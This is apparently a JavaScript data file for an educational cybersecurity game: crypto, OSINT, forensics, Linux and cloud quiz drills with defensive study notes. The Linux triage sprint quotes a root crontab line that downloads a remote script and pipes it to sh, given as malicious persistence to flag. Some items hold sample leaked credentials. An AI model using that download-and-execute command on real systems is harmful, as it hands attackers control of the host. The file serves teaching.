// Phase C Batch 2: Academy Gymnasium & Cyber Expo Hall (5 Specialist Study Tracks x 3 Tiers = 15 Drills)
// Focused single-topic training with real Prerequisite Tiering (Tier 1 -> Tier 2 -> Tier 3),
// hands-on tactile mechanics (Caesar/XOR Dial, Artifact Spotter, Chmod Bit Lock, Command Chips, Firewall/IAM Switches),
// Mastery Stars, Tier 3 Best Times, and 5 unlockable Specialist Field Guide Cards!

export const GYM_TRACK_ORDER = ['crypto', 'osint', 'forensics', 'linux', 'cloud'];

export const GYM_TRACKS = {
  crypto: {
    id: 'crypto',
    mentorTarget: 'mentor_crypto',
    mentorName: 'CRYPTO MENTOR',
    title: 'CRYPTOGRAPHY TRACK',
    courtSpot: 'Northwest Booth',
    accent: '#38bdf8',
    tagline: 'Encoding vs. Hashing, Live Caesar & XOR Decoding, & TLS Public-Key Mastery',
    studyNotes: [
      'Encoding (Base64 / URL): Changes format with NO secret key. Anyone can reverse it immediately.',
      'Hashing (SHA-256): One-way digital fingerprint! Great for verifying file integrity and storing salted passwords, never reversible.',
      'Encryption (AES / RSA): Scrambles data using a key. Symmetric (AES) uses 1 shared key; Asymmetric (RSA/TLS) uses a Public Key + Private Key pair!',
      'Caesar Shift rotates letters by N places; XOR applies a byte key twice to recover the exact original text (A ^ K ^ K = A).'
    ],
    guideCard: {
      id: 'guide_gym_crypto',
      title: 'Expo Specialist: Cryptography Mastery',
      bullets: [
        'Encoding (Base64) = reversible format with NO key | Hashing (SHA-256) = one-way integrity fingerprint | Encryption (AES/RSA) = secret-key protection.',
        'Classic Ciphers (Caesar, XOR): Great for learning crypto basics, never safe for real production secrets because key spaces are tiny.',
        'Public vs. Private Keys: Encrypt to someone\'s Public Key so only their Private Key can read it; Sign with your Private Key so anyone can verify with your Public Key!',
        'Modern Crypto Rules: Reject MD5/SHA-1/AES-ECB; always use SHA-256+, AES-GCM, and verified non-expired TLS certificates.'
      ]
    },
    tiers: [
      {
        id: 'gym_crypto_t1',
        tier: 1,
        title: 'Encoding, Hashing, or Encryption?',
        subtitle: 'Fundamentals | Classify 4 real crypto outputs',
        prereqId: null,
        mechanic: 'sorter',
        goal: 'Inspect each sample output and sort it into ENCODING (no key), HASHING (one-way), or ENCRYPTION (secret key)!',
        buckets: [
          { id: 'encode', label: 'ENCODING' },
          { id: 'hash', label: 'HASHING' },
          { id: 'encrypt', label: 'ENCRYPTION' }
        ],
        items: [
          {
            badge: 'SAMPLE 1 / 4',
            title: 'Q3liZXIgQWNhZGVteQ==',
            detail: 'Trailing "==" padding, reversible instantly in any browser with zero secret key.',
            answer: 'encode',
            okMsg: 'Base64 Encoding! Format conversion only, never confidentiality.',
            wrongHint: 'Notice the "==" padding and zero key needed: that is Base64 ENCODING!'
          },
          {
            badge: 'SAMPLE 2 / 4',
            title: 'e3b0c44298fc1c149afbf4c8996fb924...',
            detail: 'Fixed 64-hex SHA-256 digest used to verify an installer download was never modified.',
            answer: 'hash',
            okMsg: 'SHA-256 Hashing! One-way integrity fingerprint.',
            wrongHint: 'A fixed-length one-way integrity fingerprint (SHA-256) is HASHING!'
          },
          {
            badge: 'SAMPLE 3 / 4',
            title: 'AES-256-GCM Ciphertext + 256-bit Key',
            detail: 'Protects dorm backup files so only someone holding the secret AES key can read them.',
            answer: 'encrypt',
            okMsg: 'AES-256-GCM Encryption! Two-way confidentiality locked with a secret key.',
            wrongHint: 'Two-way protection requiring a secret key to unlock is ENCRYPTION!'
          },
          {
            badge: 'SAMPLE 4 / 4',
            title: 'campus%20badge%20trial%21',
            detail: 'URL Percent-Encoding replacing spaces with %20 so links travel cleanly over HTTP.',
            answer: 'encode',
            okMsg: 'URL Encoding! Pure character formatting with no key.',
            wrongHint: 'Replacing spaces with %20 needs no secret key: that is ENCODING!'
          }
        ]
      },
      {
        id: 'gym_crypto_t2',
        tier: 2,
        title: 'Live Caesar & XOR Decoder Lab',
        subtitle: 'Applied Analysis | Turn the live cipher dial & XOR byte key',
        prereqId: 'gym_crypto_t1',
        mechanic: 'cipher_dial',
        goal: 'Rotate the live Caesar Shift Dial (or XOR Key) until the scrambled signal snaps into real English, then tap LOCK PLAINTEXT!',
        rounds: [
          {
            kind: 'caesar',
            label: 'SIGNAL 1 / 2 // CAESAR SHIFT',
            ciphertext: 'FBEHU DFDGHPB',
            targetShift: 3, // shift backward by 3 -> CYBER ACADEMY
            plaintext: 'CYBER ACADEMY',
            clue: 'Each letter was shifted forward in the alphabet. Dial backward until a real campus phrase appears!'
          },
          {
            kind: 'xor',
            label: 'SIGNAL 2 / 2 // SINGLE-BYTE XOR',
            hexBytes: [0x17, 0x14, 0x11, 0x12, 0x10, 0x74],
            keys: [0x10, 0x2a, 0x42, 0x55],
            targetKey: 0x55,
            plaintext: 'BADGE!',
            clue: 'Test each 1-byte XOR key (0x10, 0x2A, 0x42, 0x55) to XOR every hex byte back to readable ASCII!'
          }
        ]
      },
      {
        id: 'gym_crypto_t3',
        tier: 3,
        title: 'TLS & Public-Key Boss Sprint',
        subtitle: 'Timed Challenge | Best Time + Specialist Guide Card',
        prereqId: 'gym_crypto_t2',
        timed: true,
        mechanic: 'sorter',
        goal: 'Beat the clock! Solve all 4 asymmetric crypto & TLS verification calls cleanly to master the Cryptography Track!',
        buckets: [
          { id: 'pub', label: 'PUBLIC KEY / SAFE' },
          { id: 'priv', label: 'PRIVATE KEY / SIGN' },
          { id: 'reject', label: 'REJECT / WEAK' }
        ],
        items: [
          {
            badge: 'SPRINT 1 / 4',
            title: 'Encrypt a secret note so ONLY Dean Vera can read it',
            detail: 'Which key of Dean Vera\'s pair do you encrypt the message with?',
            answer: 'pub',
            okMsg: 'Encrypt with Vera\'s PUBLIC key so ONLY her private key can decrypt it!',
            wrongHint: 'Anyone encrypts using the recipient\'s PUBLIC key; only their Private key unlocks it!'
          },
          {
            badge: 'SPRINT 2 / 4',
            title: 'Digitally sign a Campus Patch so anyone can verify it came from you',
            detail: 'Which key creates an unforgeable digital signature?',
            answer: 'priv',
            okMsg: 'Sign with your PRIVATE key; everyone verifies using your Public key!',
            wrongHint: 'You always SIGN with your own PRIVATE key so nobody else can forge your signature!'
          },
          {
            badge: 'SPRINT 3 / 4',
            title: 'Legacy portal hashing passwords with raw unsalted MD5',
            detail: 'MD5 has known collisions and cracks at billions of guesses per second.',
            answer: 'reject',
            okMsg: 'Rejected! Always use slow salted Argon2id or bcrypt for passwords.',
            wrongHint: 'Raw MD5 is broken and unsafe for passwords: REJECT / WEAK!'
          },
          {
            badge: 'SPRINT 4 / 4',
            title: 'TLS cert for "cyber-academy.edu" issued to "free-login.xyz" (Expired 2023)',
            detail: 'Browser warns CN/SAN mismatch + expired validity date.',
            answer: 'reject',
            okMsg: 'Rejected! Mismatched or expired TLS certificates indicate a MITM or misconfiguration!',
            wrongHint: 'Wrong hostname + expired certificate must always be REJECTED!'
          }
        ]
      }
    ]
  },

  osint: {
    id: 'osint',
    mentorTarget: 'mentor_osint',
    mentorName: 'OSINT MENTOR',
    title: 'OSINT RECON TRACK',
    courtSpot: 'Northeast Booth',
    accent: '#fbbf24',
    tagline: 'EXIF Photo Leaks, Public Git/DNS Exposure, & Passive Recon Speed Sprint',
    studyNotes: [
      'OSINT (Open-Source Intelligence) gathers ONLY publicly available clues without touching or hacking private servers.',
      'Photo EXIF Metadata can quietly embed exact GPS coordinates, camera model, and timestamps unless stripped before posting!',
      'Public code repos (.env files, hardcoded API keys) and DNS TXT/subdomain records often leak staging portals unintentionally.',
      'Good defenders run passive OSINT on their OWN organization first so they clean up leaks before attackers notice!'
    ],
    guideCard: {
      id: 'guide_gym_osint',
      title: 'Expo Specialist: OSINT & Public Footprint',
      bullets: [
        'Passive vs. Active: OSINT reads public data (EXIF, DNS, WHOIS, Certificate Transparency, public Git) without probing private networks.',
        'Strip Photo EXIF: Disable geotagging or scrub EXIF metadata before uploading campus or workplace photos online.',
        'Protect Public Repos: Never commit .env files, tokens, or internal admin URLs; add .env to .gitignore and rotate leaked keys immediately.',
        'Subdomain Hygiene: Old staging DNS records (dev-admin, beta) appear in public Certificate Transparency logs.'
      ]
    },
    tiers: [
      {
        id: 'gym_osint_t1',
        tier: 1,
        title: 'Photo EXIF & Profile Leak Spotter',
        subtitle: 'Fundamentals | Tap the 3 sensitive leaks in a public post',
        prereqId: null,
        mechanic: 'spotter',
        goal: 'A student posted a selfie from the server lab! Tap ONLY the 3 risky OSINT leaks (leave safe public details unselected), then tap VERIFY!',
        artifactTitle: 'PUBLIC SOCIAL POST // CAMPUS_SELFIE.JPG',
        targetCount: 3,
        lines: [
          { id: 'l1', text: 'Caption: "Love sunny Fridays on campus! #CyberClub"', isTarget: false },
          { id: 'l2', text: 'EXIF GPS: 35.6812 N, 139.7671 E (Exact Server Room Wing)', isTarget: true },
          { id: 'l3', text: 'Image Resolution: 1920 x 1080 px (Standard sRGB)', isTarget: false },
          { id: 'l4', text: 'Background Sticky Note: "staging-admin.cyber-lab.internal / pin 4481"', isTarget: true },
          { id: 'l5', text: 'Lanyard Photo Zoom: Visible RFID Facility Code #0884-B', isTarget: true },
          { id: 'l6', text: 'Camera Aspect Ratio: 16:9 Landscape', isTarget: false }
        ],
        wrongHint: 'Look for physical/internal secrets an outsider could abuse: GPS location, internal staging URL/PIN on a sticky note, and visible RFID badge code!'
      },
      {
        id: 'gym_osint_t2',
        tier: 2,
        title: 'Public Git & DNS Recon Audit',
        subtitle: 'Applied Analysis | Flag 3 exposed secrets in public records',
        prereqId: 'gym_osint_t1',
        mechanic: 'spotter',
        goal: 'Audit the Cyber Club\'s public GitHub repo & DNS records! Tap ONLY the 3 dangerous public exposures, then tap VERIFY!',
        artifactTitle: 'PUBLIC REPO + DIG DNS OUTPUT',
        targetCount: 3,
        lines: [
          { id: 'd1', text: 'README.md: "Open-source club website built with Vite + HTML."', isTarget: false },
          { id: 'd2', text: 'Commit #8f2a (.env): DB_PASS="SunnysideAdmin2026!"', isTarget: true },
          { id: 'd3', text: 'DNS A Record: www.cyber-academy.edu -> 104.21.48.9', isTarget: false },
          { id: 'd4', text: 'Cert Transparency Log: dev-backup-db.cyber-academy.edu (Public)', isTarget: true },
          { id: 'd5', text: 'LICENSE: MIT Open Source License (2026)', isTarget: false },
          { id: 'd6', text: 'config.js Line 12: const STRIPE_LIVE_KEY = "sk_live_99a8c..."', isTarget: true }
        ],
        wrongHint: 'README, public www A-records, and MIT licenses are normal! Flag the committed .env password, exposed dev-backup-db subdomain, and live secret key!'
      },
      {
        id: 'gym_osint_t3',
        tier: 3,
        title: 'Passive OSINT Speed Sprint',
        subtitle: 'Timed Challenge | Best Time + Specialist Guide Card',
        prereqId: 'gym_osint_t2',
        timed: true,
        mechanic: 'sorter',
        goal: 'Beat the clock! Classify each reconnaissance action as PASSIVE OSINT (legal public lookup) or ACTIVE / OUT OF SCOPE!',
        buckets: [
          { id: 'passive', label: 'PASSIVE OSINT' },
          { id: 'active', label: 'ACTIVE / INTRUSIVE' }
        ],
        items: [
          {
            badge: 'SPRINT 1 / 4',
            title: 'Reading public Certificate Transparency logs (crt.sh) for subdomains',
            detail: 'Queries public third-party certificate ledgers without touching the target server.',
            answer: 'passive',
            okMsg: 'Passive OSINT! Public ledger lookup sends zero packets to the target.',
            wrongHint: 'crt.sh is a public certificate log, so checking it is PASSIVE OSINT!'
          },
          {
            badge: 'SPRINT 2 / 4',
            title: 'Running an unapproved brute-force login script against campus SSH',
            detail: 'Sends thousands of noisy login attempts directly to a private server.',
            answer: 'active',
            okMsg: 'Active / Out of Scope! Never run unauthorized attacks or brute-forcing.',
            wrongHint: 'Sending login attempts directly against a target server is ACTIVE / INTRUSIVE!'
          },
          {
            badge: 'SPRINT 3 / 4',
            title: 'Inspecting Wayback Machine snapshots of old public club pages',
            detail: 'Reads archived public web pages hosted by the Internet Archive.',
            answer: 'passive',
            okMsg: 'Passive OSINT! Reading public web archives never touches the target.',
            wrongHint: 'Wayback Machine holds public historical snapshots: that is PASSIVE OSINT!'
          },
          {
            badge: 'SPRINT 4 / 4',
            title: 'Reviewing a public GitHub commit history for accidentally pushed API keys',
            detail: 'Audits publicly visible commits to alert the owner to rotate leaked keys.',
            answer: 'passive',
            okMsg: 'Passive OSINT! Auditing public repos is a classic defensive recon check.',
            wrongHint: 'Inspecting public Git commits without touching private hosts is PASSIVE OSINT!'
          }
        ]
      }
    ]
  },

  forensics: {
    id: 'forensics',
    mentorTarget: 'mentor_forensics',
    mentorName: 'FORENSICS MENTOR',
    title: 'DIGITAL FORENSICS TRACK',
    courtSpot: 'Southwest Booth',
    accent: '#f472b6',
    tagline: 'File Magic Bytes, Polyglot & Timeline Carving, & Chain-of-Custody Sprint',
    studyNotes: [
      'Never trust a file extension like ".jpg"! Inspect the first 4 Hex Magic Bytes to know what a file truly is.',
      'Common Magic Bytes: PNG = 89 50 4E 47 | PDF = 25 50 44 46 (%PDF) | ZIP/DOCX = 50 4B 03 04 (PK..) | JPEG = FF D8 FF E0.',
      'Golden Rule of Forensics: ALWAYS work on a verified read-only COPY (never edit original evidence) and record its SHA-256 hash!',
      'Hidden payloads often lurk after EOF markers (like trailing bytes after a PNG IEND footer) or inside double extensions (report.pdf.exe).'
    ],
    guideCard: {
      id: 'guide_gym_forensics',
      title: 'Expo Specialist: Digital Forensics Lab',
      bullets: [
        'Magic Bytes Truth: 89 50 4E 47 = PNG | 25 50 44 46 = PDF | 50 4B 03 04 = ZIP | FF D8 FF E0 = JPEG | 4D 5A = Windows EXE (MZ).',
        'Chain of Custody: Acquire a bit-for-bit forensic image, hash it with SHA-256 immediately, and analyze ONLY the copy.',
        'Polyglot & Trailing Data: Viewers stop at PNG IEND or JPEG FFD9, so analysts inspect trailing bytes for appended archives or scripts.',
        'Order of Volatility: Capture fleeting RAM & live network connections BEFORE pulling the plug or imaging slower hard drives!'
      ]
    },
    tiers: [
      {
        id: 'gym_forensics_t1',
        tier: 1,
        title: 'Hex Magic-Byte Inspector',
        subtitle: 'Fundamentals | Identify 4 disguised files by raw hex headers',
        prereqId: null,
        mechanic: 'sorter',
        goal: 'Someone renamed 4 files to ".tmp"! Inspect each file\'s raw Hex Magic Bytes and identify its TRUE file format!',
        buckets: [
          { id: 'png', label: 'PNG IMAGE' },
          { id: 'pdf', label: 'PDF DOC' },
          { id: 'zip', label: 'ZIP ARCHIVE' },
          { id: 'exe', label: 'WINDOWS EXE' }
        ],
        items: [
          {
            badge: 'FILE 1 / 4 // evidence_01.tmp',
            title: 'HEX: 89 50 4E 47 0D 0A 1A 0A',
            detail: 'ASCII hint: ".PNG...." standard lossless raster header.',
            answer: 'png',
            okMsg: 'PNG Image! 89 50 4E 47 is the classic PNG magic signature.',
            wrongHint: 'Look at the ASCII letters inside 50 4E 47 -> P-N-G!'
          },
          {
            badge: 'FILE 2 / 4 // evidence_02.tmp',
            title: 'HEX: 25 50 44 46 2D 31 2E 37',
            detail: 'ASCII hint: "%PDF-1.7" portable document header.',
            answer: 'pdf',
            okMsg: 'PDF Document! 25 50 44 46 decodes directly to "%PDF".',
            wrongHint: '25 50 44 46 translates to "%PDF" in ASCII!'
          },
          {
            badge: 'FILE 3 / 4 // evidence_03.tmp',
            title: 'HEX: 50 4B 03 04 14 00 00 00',
            detail: 'ASCII hint: "PK.." named after Phil Katz (compressed archive).',
            answer: 'zip',
            okMsg: 'ZIP Archive! 50 4B 03 04 ("PK") marks ZIP, DOCX, and APK containers.',
            wrongHint: '50 4B 03 04 ("PK") is the signature of a ZIP archive!'
          },
          {
            badge: 'FILE 4 / 4 // notes_safe.pdf.tmp',
            title: 'HEX: 4D 5A 90 00 03 00 00 00',
            detail: 'ASCII hint: "MZ.." disguised as a PDF note, actually a compiled program!',
            answer: 'exe',
            okMsg: 'Windows EXE! 4D 5A ("MZ") exposes a disguised executable immediately.',
            wrongHint: '4D 5A ("MZ") is the classic magic header of a Windows EXE executable!'
          }
        ]
      },
      {
        id: 'gym_forensics_t2',
        tier: 2,
        title: 'Forensic Disk & PCAP Evidence Spotter',
        subtitle: 'Applied Analysis | Tap the 3 genuine tampering indicators',
        prereqId: 'gym_forensics_t1',
        mechanic: 'spotter',
        goal: 'Inspect this laptop\'s forensic triage slice! Tap ONLY the 3 real tampering / exfiltration artifacts, then tap VERIFY!',
        artifactTitle: 'FORENSIC TRIAGE // LAPTOP_IMAGE_04',
        targetCount: 3,
        lines: [
          { id: 'f1', text: '08:15:02 | SHA-256 backup_clean.zip matches verified gold checksum', isTarget: false },
          { id: 'f2', text: '09:42:11 | mascot.png has 4,210 trailing bytes AFTER IEND footer', isTarget: true },
          { id: 'f3', text: '09:45:00 | System clock synced cleanly via campus NTP server', isTarget: false },
          { id: 'f4', text: '09:48:19 | Downloads/schedule.pdf.exe (Magic Bytes: 4D 5A / MZ)', isTarget: true },
          { id: 'f5', text: '09:51:04 | PCAP DNS Burst: 14x hex-chunk queries to *.exfil.lab', isTarget: true },
          { id: 'f6', text: '10:00:00 | Normal HTTPS GET /syllabus.pdf (HTTP 200 OK)', isTarget: false }
        ],
        wrongHint: 'Verified checksums, NTP sync, and syllabus downloads are benign! Tap the trailing bytes after IEND, the double-extension MZ exe, and the DNS exfil burst!'
      },
      {
        id: 'gym_forensics_t3',
        tier: 3,
        title: 'Chain-of-Custody & Volatility Sprint',
        subtitle: 'Timed Challenge | Best Time + Specialist Guide Card',
        prereqId: 'gym_forensics_t2',
        timed: true,
        mechanic: 'sorter',
        goal: 'Beat the clock! Make 4 textbook forensic responder calls (DO FIRST / VALID vs. FORENSIC VIOLATION)!',
        buckets: [
          { id: 'good', label: 'PROPER FORENSICS' },
          { id: 'bad', label: 'VIOLATION / DON\'T' }
        ],
        items: [
          {
            badge: 'SPRINT 1 / 4',
            title: 'Capture volatile RAM memory BEFORE rebooting a compromised lab host',
            detail: 'Order of Volatility: RAM & active sockets vanish the instant power drops.',
            answer: 'good',
            okMsg: 'Proper Forensics! Always capture volatile RAM before slower storage or shutdown.',
            wrongHint: 'RAM disappears on reboot, so capturing volatile memory first is PROPER FORENSICS!'
          },
          {
            badge: 'SPRINT 2 / 4',
            title: 'Open and run suspicious malware directly on the original USB evidence drive',
            detail: 'Modifies timestamps, writes temp files, and destroys original SHA-256 integrity.',
            answer: 'bad',
            okMsg: 'Violation caught! Always hash and analyze an isolated read-only copy.',
            wrongHint: 'Touching or running files on original evidence breaks Chain of Custody: VIOLATION!'
          },
          {
            badge: 'SPRINT 3 / 4',
            title: 'Record SHA-256 hash immediately after imaging & log every hand-off',
            detail: 'Proves in court or incident review that the evidence stayed 100% unaltered.',
            answer: 'good',
            okMsg: 'Proper Forensics! Hashing + hand-off logs establish airtight Chain of Custody.',
            wrongHint: 'Hashing right after imaging and logging hand-offs is textbook PROPER FORENSICS!'
          },
          {
            badge: 'SPRINT 4 / 4',
            title: 'Wipe the lab server immediately without preserving any logs or disk image',
            detail: 'Erases root-cause proof so the attacker simply walks back in tomorrow.',
            answer: 'bad',
            okMsg: 'Violation caught! Preserve forensic evidence before rebuilding so root cause is fixed.',
            wrongHint: 'Wiping a breached machine before preserving logs destroys all evidence: VIOLATION!'
          }
        ]
      }
    ]
  },

  linux: {
    id: 'linux',
    mentorTarget: 'mentor_linux',
    mentorName: 'LINUX MENTOR',
    title: 'LINUX & OPS TRACK',
    courtSpot: 'Southeast Booth',
    accent: '#4ade80',
    tagline: 'Essential Shell Commands, Live chmod Octal Lock, & Linux Triage Sprint',
    studyNotes: [
      'ls -la reveals hidden dotfiles (names starting with ".") plus exact rwx file permissions and owners.',
      'grep -i "pattern" file searches inside logs fast; ps aux lists every running process on the system.',
      'chmod Octal Math: Read (R) = 4, Write (W) = 2, Execute (X) = 1. Add each digit for Owner / Group / Other!',
      'Classic Safe Permissions: Private SSH keys = 600 (rw-------) | Public web/config files = 644 (rw-r--r--) | Executable scripts = 755 (rwxr-xr-x).'
    ],
    guideCard: {
      id: 'guide_gym_linux',
      title: 'Expo Specialist: Linux Shell & Permissions',
      bullets: [
        'Daily Recon Commands: ls -la (hidden files & perms), grep -i "Failed" /var/log/auth.log (log search), ps aux (live processes), crontab -l (scheduled tasks).',
        'Octal Permission Formula: R=4, W=2, X=1 -> 7=rwx, 6=rw-, 5=r-x, 4=r--, 0=---.',
        'Least-Privilege chmod: Never run chmod 777! Use 600 for private SSH keys (id_rsa), 644 for normal docs/configs, and 755 for runnable scripts.',
        'SSH Hardening: Disable PermitRootLogin, prefer SSH key authentication over passwords, and inspect /etc/crontab for persistence.'
      ]
    },
    tiers: [
      {
        id: 'gym_linux_t1',
        tier: 1,
        title: 'Shell Command Chip Builder',
        subtitle: 'Fundamentals | Assemble 3 real Linux ops commands',
        prereqId: null,
        mechanic: 'cmd_builder',
        goal: 'Tap the command chips in order to build each real Linux administration command, then tap RUN COMMAND!',
        tasks: [
          {
            label: 'COMMAND 1 / 3 // REVEAL HIDDEN FILES',
            prompt: 'List ALL files in the current folder, including hidden dotfiles and permissions.',
            expected: ['ls', '-la'],
            chips: ['ls', '-la', 'cat', 'rm', 'ps', '-rf'],
            simOutput: 'drwxr-xr-x  .hidden_key   -rw-------  kiosk.conf',
            wrongHint: 'Use "ls" with the "-la" flag (long format + all hidden dotfiles)!'
          },
          {
            label: 'COMMAND 2 / 3 // HUNT FAILED LOGINS',
            prompt: 'Search "/var/log/auth.log" for lines containing the word "Failed".',
            expected: ['grep', 'Failed', '/var/log/auth.log'],
            chips: ['grep', 'Failed', '/var/log/auth.log', 'ls', 'chmod', '600'],
            simOutput: 'May 12 02:14 sshd: Failed password for invalid user admin from 10.0.9.4',
            wrongHint: 'Syntax: grep <pattern> <filepath> -> grep Failed /var/log/auth.log!'
          },
          {
            label: 'COMMAND 3 / 3 // INSPECT RUNNING PROCESSES',
            prompt: 'Display every currently running process across all users on the Linux host.',
            expected: ['ps', 'aux'],
            chips: ['ps', 'aux', 'grep', 'whoami', 'pwd', 'cat'],
            simOutput: 'root  104  /usr/sbin/sshd  |  www  892  node /srv/portal.js',
            wrongHint: 'Use "ps aux" to list all active processes with owners and commands!'
          }
        ]
      },
      {
        id: 'gym_linux_t2',
        tier: 2,
        title: 'Live chmod Octal Permission Lock',
        subtitle: 'Applied Analysis | Dial R/W/X bits for 3 real server files',
        prereqId: 'gym_linux_t1',
        mechanic: 'chmod_lock',
        goal: 'Toggle Owner, Group, and Other R(4) / W(2) / X(1) bits to set the exact safest Linux permission for each file!',
        files: [
          {
            name: '~/.ssh/id_rsa (Private SSH Key)',
            desc: 'MUST be readable & writable ONLY by Owner, with ZERO access for Group or Other! (Target: 600)',
            targetOctal: '600',
            startBits: [true, true, true, true, true, false, true, false, false], // 764
            wrongHint: 'Private SSH keys need Owner R+W (6), Group --- (0), Other --- (0) -> 600!'
          },
          {
            name: '/var/www/index.html (Campus Web Page)',
            desc: 'Owner can Read+Write; Group and Other can Read ONLY (no Write, no Execute! Target: 644)',
            targetOctal: '644',
            startBits: [true, true, false, true, true, false, true, true, false], // 666
            wrongHint: 'Web HTML needs Owner R+W (6), Group R (4), Other R (4) -> 644!'
          },
          {
            name: '/usr/local/bin/backup.sh (Admin Script)',
            desc: 'Owner gets Full R+W+X; Group & Other can Read+Execute ONLY (no Group/Other Write! Target: 755)',
            targetOctal: '755',
            startBits: [true, true, true, true, true, true, true, true, true], // 777
            wrongHint: 'Shared runnable scripts need Owner R+W+X (7), Group R+X (5), Other R+X (5) -> 755!'
          }
        ]
      },
      {
        id: 'gym_linux_t3',
        tier: 3,
        title: 'Linux Incident Triage Sprint',
        subtitle: 'Timed Challenge | Best Time + Specialist Guide Card',
        prereqId: 'gym_linux_t2',
        timed: true,
        mechanic: 'sorter',
        goal: 'Beat the clock! Classify 4 live Linux host findings as SAFE / HARDENED or SUSPICIOUS / MISCONFIGURED!',
        buckets: [
          { id: 'safe', label: 'SAFE / HARDENED' },
          { id: 'risk', label: 'RISK / INVESTIGATE' }
        ],
        items: [
          {
            badge: 'SPRINT 1 / 4 // /etc/crontab',
            title: '* * * * * root curl http://91.2.4.8/run.sh | sh',
            detail: 'Downloads and executes an unknown remote HTTP script as root every minute!',
            answer: 'risk',
            okMsg: 'Malicious persistence caught! Classic rogue root cronjob.',
            wrongHint: 'Piping a random HTTP script into sh as root every minute is a huge RISK!'
          },
          {
            badge: 'SPRINT 2 / 4 // /etc/ssh/sshd_config',
            title: 'PermitRootLogin no  |  PasswordAuthentication no',
            detail: 'Forces named accounts + cryptographic SSH keys instead of root passwords.',
            answer: 'safe',
            okMsg: 'Textbook SSH hardening! Blocks automated root password stuffing.',
            wrongHint: 'Disabling direct root SSH login & password auth is SAFE / HARDENED!'
          },
          {
            badge: 'SPRINT 3 / 4 // ls -l /etc/app.env',
            title: '-rwxrwxrwx (777) secrets_db.env',
            detail: 'Every local user on the box can read AND overwrite database credentials!',
            answer: 'risk',
            okMsg: 'Caught! chmod 777 on a secrets file breaks Least Privilege; lock to 600.',
            wrongHint: 'chmod 777 lets everyone read and edit secrets: definitely RISK / MISCONFIGURED!'
          },
          {
            badge: 'SPRINT 4 / 4 // ps aux',
            title: 'www-data 412 /usr/sbin/nginx -g daemon off;',
            detail: 'Standard web server running cleanly under unprivileged www-data account.',
            answer: 'safe',
            okMsg: 'Safe! Running web servers under a low-privilege service account limits blast radius.',
            wrongHint: 'Nginx running as unprivileged www-data is normal and SAFE!'
          }
        ]
      }
    ]
  },

  cloud: {
    id: 'cloud',
    mentorTarget: 'mentor_cloud',
    mentorName: 'CLOUD MENTOR',
    title: 'NETWORK & CLOUD TRACK',
    courtSpot: 'North Stage Booth',
    accent: '#60a5fa',
    tagline: 'Firewall Port Hardening, Cloud S3 & IAM Audit, & Zero-Trust Sprint',
    studyNotes: [
      'Firewall Default-Deny: Close legacy plaintext ports (23 Telnet, 21 FTP, unencrypted 80 HTTP) and allow only needed encrypted services (22 SSH, 53 DNS, 443 HTTPS)!',
      'Cloud Storage Safety: Block public bucket access by default, turn ON encryption at rest (AES-256/KMS), and avoid wildcards like "Action": "*" in IAM policies.',
      'Private RFC1918 IP Ranges (10.x.x.x, 172.16-31.x.x, 192.168.x.x) stay inside local networks; never expose internal databases to 0.0.0.0/0!',
      'Zero Trust = "Never Trust, Always Verify": verify identity, device health, and least-privilege scope on EVERY request, even inside campus Wi-Fi!'
    ],
    guideCard: {
      id: 'guide_gym_cloud',
      title: 'Expo Specialist: Network & Cloud Defense',
      bullets: [
        'Smart Firewall Ports: ALLOW 443 (HTTPS), 53 (DNS), and restricted 22 (SSH); BLOCK legacy plaintext 23 (Telnet) and unneeded 80 (HTTP).',
        'S3 & Bucket Hygiene: Enable BlockPublicAccess, enforce server-side encryption, and turn on versioning / MFA Delete for critical backups.',
        'IAM Least Privilege: Replace wildcard "Action": "*" / "Resource": "*" with narrow scoped permissions (like "s3:GetObject" on one bucket).',
        'Zero Trust Architecture: Never open DB ports (3306/5432) to 0.0.0.0/0; require explicit auth + encryption on every hop.'
      ]
    },
    tiers: [
      {
        id: 'gym_cloud_t1',
        tier: 1,
        title: 'Campus Firewall Port Switchboard',
        subtitle: 'Fundamentals | Allow safe services, block insecure ports',
        prereqId: null,
        mechanic: 'switchboard',
        goal: 'Configure the Campus Web Server Firewall! Set safe required ports to ALLOW and legacy plaintext ports to BLOCK, then tap APPLY POLICY!',
        onLabel: 'ALLOW',
        offLabel: 'BLOCK',
        switches: [
          {
            id: 'p22',
            title: 'PORT 22 // SSH (Encrypted Admin Shell)',
            desc: 'Used by campus admins with SSH keys for secure patching.',
            startOn: false,
            targetOn: true,
            wrongHint: 'Admins need encrypted Port 22 (SSH) set to ALLOW!'
          },
          {
            id: 'p23',
            title: 'PORT 23 // Telnet (Unencrypted Plaintext Login)',
            desc: 'Sends every password in readable cleartext across the network!',
            startOn: true,
            targetOn: false,
            wrongHint: 'Telnet (Port 23) sends passwords in plaintext: switch it to BLOCK!'
          },
          {
            id: 'p53',
            title: 'PORT 53 // DNS (Domain Name Lookups)',
            desc: 'Required so the server can resolve official security update domains.',
            startOn: false,
            targetOn: true,
            wrongHint: 'Servers need Port 53 (DNS) set to ALLOW to resolve domain names!'
          },
          {
            id: 'p80',
            title: 'PORT 80 // Plaintext HTTP Login Endpoint',
            desc: 'Unencrypted web traffic; site already enforces HTTPS-only.',
            startOn: true,
            targetOn: false,
            wrongHint: 'Block plaintext Port 80 login traffic so all visitors stay on HTTPS!'
          },
          {
            id: 'p443',
            title: 'PORT 443 // HTTPS (TLS Encrypted Web)',
            desc: 'Primary encrypted padlock port serving students safely!',
            startOn: false,
            targetOn: true,
            wrongHint: 'HTTPS (Port 443) must be ALLOW so the encrypted campus site works!'
          }
        ]
      },
      {
        id: 'gym_cloud_t2',
        tier: 2,
        title: 'Cloud Storage & IAM Policy Hardener',
        subtitle: 'Applied Analysis | Fix 5 real Cloud S3 & IAM misconfigs',
        prereqId: 'gym_cloud_t1',
        mechanic: 'switchboard',
        goal: 'Harden the Academy\'s Cloud Backup Bucket & IAM Role! Toggle every protection ON and shut OFF risky public wildcards!',
        onLabel: 'ENABLED',
        offLabel: 'OFF',
        switches: [
          {
            id: 'c_pub',
            title: 'PublicRead Bucket ACL (0.0.0.0/0 World Access)',
            desc: 'Lets anyone on the Internet download student backup archives!',
            startOn: true,
            targetOn: false,
            wrongHint: 'Shut OFF PublicRead ACL immediately so private backups are not world-readable!'
          },
          {
            id: 'c_bpa',
            title: 'BlockPublicAccess Guardrail',
            desc: 'Account-wide safety lock preventing accidental public bucket shares.',
            startOn: false,
            targetOn: true,
            wrongHint: 'Turn ON BlockPublicAccess to enforce safe defaults!'
          },
          {
            id: 'c_enc',
            title: 'Server-Side Encryption at Rest (AES-256 / KMS)',
            desc: 'Encrypts every stored object automatically inside the cloud vault.',
            startOn: false,
            targetOn: true,
